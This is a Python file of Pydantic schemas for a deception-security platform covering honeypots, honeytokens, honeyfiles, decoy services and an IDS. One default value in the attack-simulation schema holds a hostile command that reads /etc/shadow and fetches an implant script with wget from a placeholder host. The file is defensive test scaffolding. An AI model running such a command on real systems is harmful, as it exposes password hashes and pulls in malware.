from datetime import datetime
from typing import Any, Dict, List, Optional
from pydantic import BaseModel, ConfigDict, Field


class ORMModel(BaseModel):
    model_config = ConfigDict(from_attributes=True)


# --- Module 01: Cloud Honeypots ---
class HoneypotCreate(BaseModel):
    name: str = Field(..., min_length=2, max_length=120)
    service_type: str = Field(..., pattern="^(SSH|HTTP|HTTPS|FTP|TELNET)$")
    host: str = "0.0.0.0"
    port: int = Field(..., ge=1, le=65535)
    tool: str = "Built-in"
    cloud_region: str = "us-east-1"


class HoneypotSimulateAttack(BaseModel):
    source_ip: str = "185.220.101.45"
    username: str = "root"
    password_attempted: str = "Admin@2026!"
    command_or_path: str = "cat /etc/shadow; wget http://198.51.100.2/implant.sh"
    user_agent: str = "OpenSSH_8.9p1"
    payload: str = ""


class HoneypotEventOut(ORMModel):
    id: int
    honeypot_id: Optional[int]
    source_ip: str
    source_port: int
    username: str
    password_attempted: str
    command_or_path: str
    user_agent: str
    payload: str
    tool_source: str
    risk_score: float
    severity: str
    created_at: datetime


class HoneypotOut(ORMModel):
    id: int
    name: str
    service_type: str
    host: str
    port: int
    status: str
    tool: str
    cloud_region: str
    aws_instance_id: str
    interactions_count: int
    created_at: datetime


# --- Module 02: Honeynet ---
class HoneynetNodeCreate(BaseModel):
    node_name: str
    role: str
    subnet: str
    ip_address: str
    pos_x: int = 200
    pos_y: int = 200


class LateralMovementSimulate(BaseModel):
    attacker_ip: str = "45.155.205.91"
    from_node: str
    to_node: str
    protocol: str = "SSH"
    technique: str = "T1021.004 Remote Services: SSH"


# --- Module 03: Honeytokens ---
class HoneytokenCreate(BaseModel):
    name: str
    token_type: str = Field(..., pattern="^(AWS_ACCESS_KEY|API_KEY|JWT|DB_CREDENTIAL|CANARY_URL)$")
    decoy_username: str = "svc_backup_admin"
    placed_location: str = "/var/www/.env.prod"


class HoneytokenTriggerIn(BaseModel):
    token_value: str
    source_ip: str = "194.26.135.88"
    user_agent: str = "aws-cli/2.15.0 Python/3.12"
    context: str = "Unauthorized sts:GetCallerIdentity attempt"


# --- Module 04: Honeyfiles ---
class HoneyfileCreate(BaseModel):
    filename: str
    classification: str = "Top Secret"
    decoy_category: str = "Credentials"
    custom_content: Optional[str] = None


class HoneyfileSimulateAccess(BaseModel):
    event_type: str = Field("READ", pattern="^(READ|DOWNLOAD|MODIFY|DELETE)$")
    source_ip: str = "91.132.147.22"
    actor: str = "www-data"
    details: str = "Unauthorized file exfiltration attempt"


# --- Module 05: Decoy Database ---
class DecoyQueryIn(BaseModel):
    source_ip: str = "103.75.201.14"
    db_user: str = "app_readonly"
    query_text: str


# --- Module 06: Decoy Web Application ---
class DecoyLoginIn(BaseModel):
    portal_type: str = "admin_portal"
    username: str
    password: str
    source_ip: Optional[str] = None


class DecoyApiProbeIn(BaseModel):
    endpoint: str
    method: str = "GET"
    source_ip: Optional[str] = None
    payload: str = ""


# --- Module 07: Cloud Decoy Infrastructure ---
class CloudResourceCreate(BaseModel):
    resource_name: str
    resource_type: str = Field(..., pattern="^(EC2|S3|Lambda|SQS|CloudWatch)$")
    region: str = "us-east-1"


class CloudEventSimulate(BaseModel):
    resource_id: int
    principal: str = "arn:aws:iam::123456789012:user/compromised-dev"
    source_ip: str = "185.156.73.54"
    action: str = "s3:GetObject / aws-decoy-secrets/prod-keys.json"


# --- Module 08: Network Monitoring & IDS ---
class NetworkLogIngest(BaseModel):
    tool: str = Field(..., pattern="^(Suricata|Zeek)$")
    raw_log: str


class PortScanSimulate(BaseModel):
    src_ip: str = "45.83.64.11"
    dest_ip: str = "10.20.1.15"
    ports: List[int] = [21, 22, 23, 25, 80, 443, 445, 3306, 3389, 5432, 8080]


# --- Module 09: Intelligent Threat Analysis ---
class ThreatAnalyzeRequest(BaseModel):
    source_module: str = "M01 Cloud Honeypot"
    source_ip: str = "185.220.101.45"
    event_summary: str
    failed_logins: int = 12
    unique_ports_scanned: int = 8
    payload_suspicious_score: float = 0.85
    honeytoken_triggered: int = 0
    honeyfile_accessed: int = 0
    lateral_hops: int = 1
    requests_per_min: float = 45.0
    sql_injection_markers: int = 0


# --- Module 10: Real-Time Alert Management ---
class AlertStatusUpdate(BaseModel):
    status: str = Field(..., pattern="^(Open|Investigating|Contained|Resolved|False Positive)$")
    assigned_to: Optional[str] = None
    analyst_notes: Optional[str] = None


# --- Module 12: Security Reports ---
class ReportGenerateRequest(BaseModel):
    period: str = Field("daily", pattern="^(daily|weekly|monthly)$")
    title: Optional[str] = None
